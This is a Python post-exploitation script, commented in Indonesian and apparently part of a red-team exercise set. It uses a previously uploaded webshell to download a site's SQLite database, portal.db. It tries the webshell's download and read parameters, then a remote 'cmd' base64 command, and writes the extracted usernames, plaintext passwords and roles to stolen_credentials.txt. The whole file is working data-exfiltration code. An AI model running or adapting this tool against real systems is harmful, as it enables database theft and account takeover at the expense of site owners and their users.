#!/usr/bin/env python3
"""
╔══════════════════════════════════════════╗
║  TOOL #4: DATABASE EXFILTRATION         ║
║  Dibuat oleh: Red Team 2 ║
║  Specialist                                 ║
╚══════════════════════════════════════════╝

Fungsi:
  Setelah webshell deployed (oleh Exploit & Deployer) dan deface
  dilakukan (Defacing Specialist), curi database portal.db!

  Langkah:
  1. Download portal.db via webshell (file downloader)
  2. Parse SQLite database
  3. Ekstrak semua username + password
  4. Simpan ke stolen_credentials.txt

  Ini membuktikan IMPAK PENUH:
  - Bukan cuma deface (merusak tampilan)
  - Tapi juga DATA BREACH (mencuri data sensitif!)

Usage:
  python3 db_exfil.py http://127.0.0.1:8000
  python3 db_exfil.py http://127.0.0.1:8000 --target ../portal.db
"""

import os
import sys
import sqlite3
import requests
from urllib.parse import urljoin
from datetime import datetime


BANNER = r"""
  ┌─────────────────────────────────────────┐
  │  🗄️  DATABASE EXFILTRATION     │
  │  Post-Exploitation: Curi portal.db!     │
  └─────────────────────────────────────────┘
"""

BASE_DIR = os.path.dirname(os.path.abspath(__file__))


def main():
    if len(sys.argv) < 2:
        print("Usage: python3 db_exfil.py <TARGET_URL> [--target PATH]")
        print("Contoh: python3 db_exfil.py http://127.0.0.1:8000")
        print("        python3 db_exfil.py http://127.0.0.1:8000 --target ../portal.db")
        sys.exit(1)

    base_url = sys.argv[1].rstrip("/")
    target_db = "../portal.db"

    if "--target" in sys.argv:
        idx = sys.argv.index("--target")
        if idx + 1 < len(sys.argv):
            target_db = sys.argv[idx + 1]

    # Baca URL webshell (hasil kerja team)
    webshell_url_file = os.path.join(BASE_DIR, "webshell_url.txt")
    if not os.path.exists(webshell_url_file):
        print(f"[-] File webshell_url.txt tidak ditemukan!")
        print(f"    team harus upload webshell dulu:")
        print(f"    python3 upload_webshell.py {base_url}")
        sys.exit(1)

    with open(webshell_url_file) as f:
        webshell_url = f.read().strip()

    print(BANNER)
    print(f"[*] Target: {base_url}")
    print(f"[*] Webshell: {webshell_url}")
    print(f"[*] Target DB: {target_db}")
    print()

    # ================================================================
    # TAHAP 1: Download database via webshell
    # ================================================================
    print("[1/3] Mendownload portal.db via webshell...")

    download_params = {
        "action": "download",
        "file": target_db if target_db.startswith("/") else target_db,
    }

    # Coba beberapa cara download
    stolen_db_path = os.path.join(BASE_DIR, "stolen_portal.db")
    db_content = None

    # Metode 1: File downloader di webshell (?download=FILE)
    try:
        dl_params = {
            "download": target_db,
        }
        resp = requests.get(webshell_url, params=dl_params, timeout=10)
        # Validasi: response harus beneran SQLite (magic header) bukan HTML
        if resp.status_code == 200 and resp.content[:16] == b"SQLite format 3\x00":
            db_content = resp.content
            print("[+] Database didownload via ?download= (raw bytes)")
    except Exception:
        pass

    # Metode 2: File reader di webshell (?read=FILE)
    if db_content is None:
        try:
            read_params = {
                "read": target_db,
            }
            resp = requests.get(webshell_url, params=read_params, timeout=10)
            if resp.status_code == 200 and resp.content[:16] == b"SQLite format 3\x00":
                db_content = resp.content
                print("[+] Database dibaca via ?read= (raw bytes)")
        except Exception:
            pass

    # Metode 2: Gunakan command execution di webshell untuk base64 encode
    if db_content is None:
        try:
            cmd_params = {
                "cmd": f"base64 -w0 {target_db} 2>/dev/null || base64 {target_db} 2>/dev/null"
            }
            resp = requests.get(webshell_url, params=cmd_params, timeout=15)
            if resp.status_code == 200 and len(resp.text) > 100:
                import base64
                try:
                    # Extract base64 dari output HTML
                    text = resp.text
                    if "<pre" in text:
                        # Extract dari dalam <pre> tag
                        start = text.find("<pre") 
                        start = text.find(">", start) + 1
                        end = text.find("</pre>", start)
                        b64_text = text[start:end].strip()
                        # Ambil bagian setelah command echo
                        lines = b64_text.split("\n")
                        b64_data = ""
                        for line in lines:
                            line = line.strip()
                            if line and not line.startswith("┌") and not line.startswith("└") and len(line) > 40:
                                b64_data = line
                                break
                        if b64_data:
                            db_content = base64.b64decode(b64_data)
                            print("[+] Database didownload via base64 command")
                except Exception:
                    pass
        except Exception:
            pass

    # Metode 3: Gunakan download action di webshell
    if db_content is None:
        try:
            dl_params = {
                "download": target_db,
                "raw": "1",
            }
            resp = requests.get(webshell_url, params=dl_params, timeout=10)
            if resp.status_code == 200 and resp.content[:16] == b"SQLite format 3\x00":
                db_content = resp.content
                print("[+] Database didownload via download (fallback)")
        except Exception:
            pass

    if db_content is None:
        print("[-] Gagal download database via webshell.")
        print(f"[!] Coba manual: buka {webshell_url}")
        print(f"    Gunakan command: base64 {target_db}")
        print(f"    Copy output base64, decode, simpan sebagai stolen_portal.db")
        sys.exit(1)

    # Simpan database curian
    with open(stolen_db_path, "wb") as f:
        f.write(db_content)
    print(f"[+] Database tersimpan: stolen_portal.db ({len(db_content)} bytes)")

    # ================================================================
    # TAHAP 2: Parse database & ekstrak kredensial
    # ================================================================
    print("\n[2/3] Mengekstrak data dari stolen_portal.db...")

    try:
        conn = sqlite3.connect(stolen_db_path)
        conn.row_factory = sqlite3.Row
        cursor = conn.cursor()

        # List semua tabel
        tables = cursor.execute(
            "SELECT name FROM sqlite_master WHERE type='table' ORDER BY name"
        ).fetchall()

        print(f"[*] Tabel ditemukan: {', '.join(t[0] for t in tables)}")

        # Ekstrak tabel users
        users = []
        try:
            rows = cursor.execute("SELECT * FROM users").fetchall()
            if rows:
                print(f"\n  ╔══════════════════════════════════════════════╗")
                print(f"  ║  🔓 KREDENSIAL TEREKSPOSE!                  ║")
                print(f"  ╚══════════════════════════════════════════════╝\n")
                for row in rows:
                    user_data = dict(row)
                    users.append(user_data)
                    print(f"  👤 ID: {user_data.get('id', '?')}")
                    print(f"     Username : {user_data.get('username', '?')}")
                    print(f"     Password : {user_data.get('password', '?')}  ← PLAINTEXT!")
                    print(f"     Role     : {user_data.get('role', '?')}")
                    print(f"     Nama     : {user_data.get('full_name', '?')}")
                    print()
        except sqlite3.Error:
            print("[!] Tabel 'users' tidak ditemukan atau kosong.")

        # Ekstrak tabel posts (bonus intel)
        posts_count = 0
        try:
            posts = cursor.execute("SELECT COUNT(*) FROM posts").fetchone()
            posts_count = posts[0] if posts else 0
        except sqlite3.Error:
            pass

        conn.close()

    except sqlite3.Error as e:
        print(f"[-] Gagal parse database: {e}")
        print(f"[*] File tetap tersimpan di stolen_portal.db")
        sys.exit(1)

    # ================================================================
    # TAHAP 3: Simpan hasil ke file
    # ================================================================
    print(f"[3/3] Menyimpan hasil ke stolen_credentials.txt...")

    report_lines = [
        "=" * 60,
        "  STOLEN CREDENTIALS — Red Team 2",
        "  Exfiltrated by: Red Team 2",
        f"  Timestamp: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
        f"  Target: {base_url}",
        "=" * 60,
        "",
        f"Database: portal.db ({len(db_content)} bytes)",
        f"Tabel ditemukan: {', '.join(t[0] for t in tables)}",
        f"Total pengumuman: {posts_count}",
        "",
        "--- KREDENSIAL USERS ---",
        "",
    ]

    for u in users:
        report_lines.append(f"  [{u.get('role', '?').upper()}] {u.get('username', '?')}")
        report_lines.append(f"  Password: {u.get('password', '?')}  ← TERSIMPAN PLAINTEXT!")
        report_lines.append(f"  Nama: {u.get('full_name', '?')}")
        report_lines.append("")

    report_lines.extend([
        "--- DAMPAK KEAMANAN ---",
        "",
        "1. Password disimpan dalam PLAINTEXT (tidak di-hash!)",
        "2. Attacker bisa login sebagai admin kapan saja",
        "3. Seluruh data pengumuman bisa dihapus/dimodifikasi",
        "4. Database bisa di-download penuh → data breach",
        "",
        "Red Team 2 — Red Team 2 Specialist",
    ])

    report = "\n".join(report_lines)

    creds_path = os.path.join(BASE_DIR, "stolen_credentials.txt")
    with open(creds_path, "w") as f:
        f.write(report)

    print(f"[+] Laporan tersimpan: stolen_credentials.txt")
    print(f"\n{'=' * 54}")
    print(f"  🗄️  DATA EXFILTRATION BERHASIL!")
    print(f"  Red Team 2 mencuri database + kredensial!")
    print(f"  File: stolen_portal.db")
    print(f"  File: stolen_credentials.txt")
    print(f"{'=' * 54}")
    print(f"\n  BUKTI IMPAK PENUH:")
    print(f"  - Deface: Tampilan hancur")
    print(f"  - Data Breach: Data dicuri!")
    print(f"  - Kredensial admin: TERBONGKAR!\n")


if __name__ == "__main__":
    main()
